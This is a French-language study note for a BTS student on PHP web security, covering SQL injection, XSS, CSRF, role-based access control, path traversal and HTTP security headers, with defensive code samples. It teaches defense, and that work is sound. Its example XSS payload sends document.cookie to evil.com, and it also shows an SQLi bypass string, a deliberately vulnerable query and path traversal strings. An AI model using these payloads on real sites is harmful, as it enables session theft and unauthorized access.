---
langage: PHP
categorie: Sécurité Web
niveau: Avancé
tags:
  - php
  - securite
  - xss
  - csrf
  - injection-sql
  - rbac
  - owasp
projets_bts:
  - AP-PHP (eduQuiz)
  - site_portfolio
  - TP JPO
---

> [!nav] Navigation
> [[00 - Accueil|Accueil]] [[00 - Index PHP|Index PHP]] [[00 - Index par Catégorie|Catégories]] · [[PHP - Architecture MVC et Routage|← MVC & Routage]] [[PHP - Tests Unitaires (PHPUnit), Documentation et CI-CD|PHPUnit & CI/CD →]]

# PHP - Sécurité Web (XSS, CSRF, Injection SQL, RBAC)

> [!info] Pourquoi du comment
> En développement Web, la règle d'or s'appelle **Never Trust User Input** (*ne fais jamais confiance aux données venant du client*). Une requête HTTP peut être forgée en 2 secondes avec `curl` ou les DevTools, en contournant toute validation HTML/JS. La sécurité doit donc **impérativement** être assurée côté serveur PHP, selon le référentiel **OWASP Top 10** (incontournable à l'oral du BTS SIO SLAM !).

---

## 🛠️ Ce que tu as déjà mis en place en BTS

> [!example] Dans tes projets BTS
> Tu as déjà acquis d'excellents réflexes de sécurité :
> - **`AP-PHP/public/.htaccess`** : `Options -Indexes -MultiViews` pour empêcher le listage des répertoires.
> - **`AP-PHP/public/index.php` & `JPO/get_formation.php`** : échappement de sortie via `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')`.
> - **`AP-PHP/config/database.php`** : `PDO::ATTR_EMULATE_PREPARES => false` (vraies requêtes préparées côté MariaDB) et masquage des erreurs techniques (`error_log()` + HTTP 500 générique).
> - **`site_portfolio/last version/login.php`** : cookies de session durcis (`secure`, `httponly`, `samesite => 'Strict'`) et vérification de mot de passe haché via `password_verify()`.
> - **`AP-PHP/app/Middleware/` & `app/Security/`** : architecture pensée en amont (`AuthMiddleware.php`, `AuthorizationMiddleware.php`, `CsrfMiddleware.php`, `Permission.php`, `Authorization.php`), fichiers actuellement vides prêts à être implémentés ci-dessous.

---

## 🛡️ Les 4 grandes menaces Web et comment les bloquer

### 1. Injection SQL (SQLi)

- **Le danger** : concaténer une saisie utilisateur dans une requête SQL (`"SELECT * FROM users WHERE email = '" . $_POST['email'] . "'"`). Un attaquant tape `' OR '1'='1` et contourne l'authentification ou extrait toute la base.
- **La parade absolue** : **toujours** utiliser des requêtes préparées PDO avec `PDO::ATTR_EMULATE_PREPARES => false` (voir [[PHP - Connexion Base de Données (PDO et mysqli)]]).

```php
// ❌ VULNÉRABLE
$pdo->query("SELECT * FROM users WHERE email = '{$_POST['email']}'");

// ✅ SÉCURISÉ
$stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email');
$stmt->execute(['email' => $_POST['email'] ?? '']);
```

### 2. Faille XSS (*Cross-Site Scripting*)

- **Le danger** : afficher sans échappement un texte saisi par un utilisateur (ex: `<script>fetch('https://evil.com?c='+document.cookie)</script>`). Le navigateur des autres visiteurs exécute le script malveillant !
- **La parade** : échapper **à l'affichage** (pas à l'insertion en BDD) chaque donnée dynamique dans les vues HTML avec `htmlspecialchars($str, ENT_QUOTES, 'UTF-8')`, et activer `httponly => true` sur le cookie de session.

> [!warning] Point de vigilance
> Dans `TP2_IHM_AUBIN_KASTNER/script.php` et `JPO/JPO_resultat.php`, les champs `$_POST` étaient affichés bruts (`echo "<p> $nom </p>"`) : un simple `<script>alert('XSS')</script>` dans le champ *Nom* s'exécutait directement dans la page !

### 3. Faille CSRF (*Cross-Site Request Forgery*)

- **Le danger** : un site piégé envoie une requête `POST` invisible vers `https://eduquiz.fr/quiz/delete` en profitant du fait que ton navigateur joint automatiquement ton cookie de session.
- **La parade** : un **jeton CSRF** aléatoire stocké en session et vérifié en temps constant (`hash_equals`) sur chaque formulaire `POST`, en complément de `SameSite=Lax/Strict`.

Implémentation prête pour `AP-PHP/app/Middleware/CsrfMiddleware.php` :

```php
<?php
declare(strict_types=1);

namespace App\Middleware;

class CsrfMiddleware
{
    public static function generateToken(): string
    {
        if (empty($_SESSION['csrf_token'])) {
            $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
        }
        return $_SESSION['csrf_token'];
    }

    public static function field(): string
    {
        $token = htmlspecialchars(self::generateToken(), ENT_QUOTES, 'UTF-8');
        return '<input type="hidden" name="csrf_token" value="' . $token . '">';
    }

    public function handle(): void
    {
        if ($_SERVER['REQUEST_METHOD'] === 'POST') {
            $submitted = $_POST['csrf_token'] ?? '';
            $expected  = $_SESSION['csrf_token'] ?? '';

            if (!is_string($submitted) || !hash_equals($expected, $submitted)) {
                http_response_code(403);
                exit('Jeton CSRF invalide ou expiré.');
            }
        }
    }
}
```

Et dans chaque formulaire HTML de tes vues :
```html
<form method="POST" action="/quiz/create">
    <?= \App\Middleware\CsrfMiddleware::field() ?>
    <!-- Tes champs de formulaire -->
</form>
```

### 4. Contrôle d'accès & RBAC (*Role-Based Access Control*)

- **Authentification** (*qui es-tu ?*) $\neq$ **Autorisation** (*as-tu le droit de faire cette action ?*).
- Dans **eduQuiz** (`AP-PHP`), tu as 3 rôles typiques : `etudiant`, `formateur` et `admin`. Un étudiant authentifié ne doit pas pouvoir accéder à `/admin/users` ou `/quiz/create` simplement en tapant l'URL !

Implémentation prête pour `AP-PHP/app/Security/Permission.php` et `Authorization.php` :

```php
<?php
declare(strict_types=1);

namespace App\Security;

enum Permission: string
{
    case QUIZ_PASS   = 'quiz.pass';
    case QUIZ_CREATE = 'quiz.create';
    case QUIZ_DELETE = 'quiz.delete';
    case USER_MANAGE = 'user.manage';
}
```

```php
<?php
declare(strict_types=1);

namespace App\Security;

class Authorization
{
    private const ROLE_PERMISSIONS = [
        'etudiant'  => [Permission::QUIZ_PASS],
        'formateur' => [Permission::QUIZ_PASS, Permission::QUIZ_CREATE, Permission::QUIZ_DELETE],
        'admin'     => [Permission::QUIZ_PASS, Permission::QUIZ_CREATE, Permission::QUIZ_DELETE, Permission::USER_MANAGE],
    ];

    public static function can(?array $user, Permission $permission): bool
    {
        if ($user === null || empty($user['role'])) {
            return false;
        }
        $perms = self::ROLE_PERMISSIONS[$user['role']] ?? [];
        return in_array($permission, $perms, true);
    }
}
```

Et son middleware `AuthorizationMiddleware.php` :

```php
<?php
declare(strict_types=1);

namespace App\Middleware;

use App\Security\Authorization;
use App\Security\Permission;

class AuthorizationMiddleware
{
    public function __construct(private Permission $required) {}

    public function handle(): void
    {
        if (!Authorization::can($_SESSION['user'] ?? null, $this->required)) {
            http_response_code(403);
            exit('Accès interdit : droits insuffisants.');
        }
    }
}
```

---

## 🖼️ Servir des fichiers privés en sécurité & Protection Path Traversal

> [!info] Pourquoi du comment
> Si une image, un PDF ou un justificatif doit être **réservé aux utilisateurs connectés**, tu ne dois **jamais** le placer dans `public/` (sinon n'importe qui devinant son URL peut le télécharger sans être authentifié). On le stocke dans un dossier **`private/` hors racine web**, et on crée un script proxy PHP qui vérifie la session avant d'envoyer le fichier.

> [!example] Dans tes projets BTS (`GitHub/PortFolio/site_portfolio/public/img.php`)
> Tu as mis en place exactement ce pattern professionnel dans la version GitHub de ton portfolio :
> - Vérification de session (`403 Forbidden` si non connecté) ;
> - **Protection contre le Path Traversal** (`../../.env` ou `../../etc/passwd`) grâce à **`basename()`**, qui supprime tout chemin de dossier du paramètre `$_GET['img']` ;
> - Détection automatique du type MIME (`mime_content_type`) et support du téléchargement forcé (`?dl=1` → `Content-Disposition: attachment`).

```php
<?php
session_start();
if (!isset($_SESSION['authenticated']) || $_SESSION['authenticated'] !== true) {
    http_response_code(403);
    exit;
}

// basename() neutralise toute attaque Path Traversal (ex: ?img=../../config.php)
$img = basename($_GET['img'] ?? '');
$candidates = [
    __DIR__ . '/../private/images/' . $img,
    __DIR__ . '/images/' . $img,
];

$path = null;
if ($img !== '') {
    foreach ($candidates as $p) {
        if (is_file($p)) { // Préférer is_file() à file_exists() pour exclure les dossiers
            $path = $p;
            break;
        }
    }
}

if ($path === null) {
    http_response_code(404);
    exit;
}

header('Content-Type: ' . mime_content_type($path));
if (isset($_GET['dl']) && $_GET['dl'] !== '0') {
    header('Content-Disposition: attachment; filename="' . basename($img) . '"');
}
header('Content-Length: ' . filesize($path));
readfile($path);
```

---

## 🔒 En-têtes HTTP de sécurité (bonus pro)

> [!tip] Bonne pratique — Durcir les réponses HTTP dans `public/index.php` ou `.htaccess`
> Ajouter ces quelques en-têtes renforce énormément la défense en profondeur :
> ```php
> header("X-Content-Type-Options: nosniff");          // Empêche le MIME-sniffing
> header("X-Frame-Options: DENY");                    // Bloque le clickjacking (iframe)
> header("Referrer-Policy: strict-origin-when-cross-origin");
> header("Content-Security-Policy: default-src 'self'; img-src 'self' data:;"); // Limite les sources JS/CSS
> ```

---

## 🔗 Liens connexes
- [[00 - Index PHP|Index PHP]]
- [[00 - Accueil]]
- [[PHP - Sessions, Cookies et Authentification]]
- [[PHP - Connexion Base de Données (PDO et mysqli)]]
- [[PHP - Architecture MVC et Routage]]
- [[SQL - DML, Transactions, Administration et Sécurité]]

> [!nav] Continuer la lecture
> [[PHP - Architecture MVC et Routage|← MVC & Routage]] [[00 - Index PHP|Index PHP]] [[00 - Accueil|Accueil]] [[PHP - Tests Unitaires (PHPUnit), Documentation et CI-CD|PHPUnit & CI/CD →]]
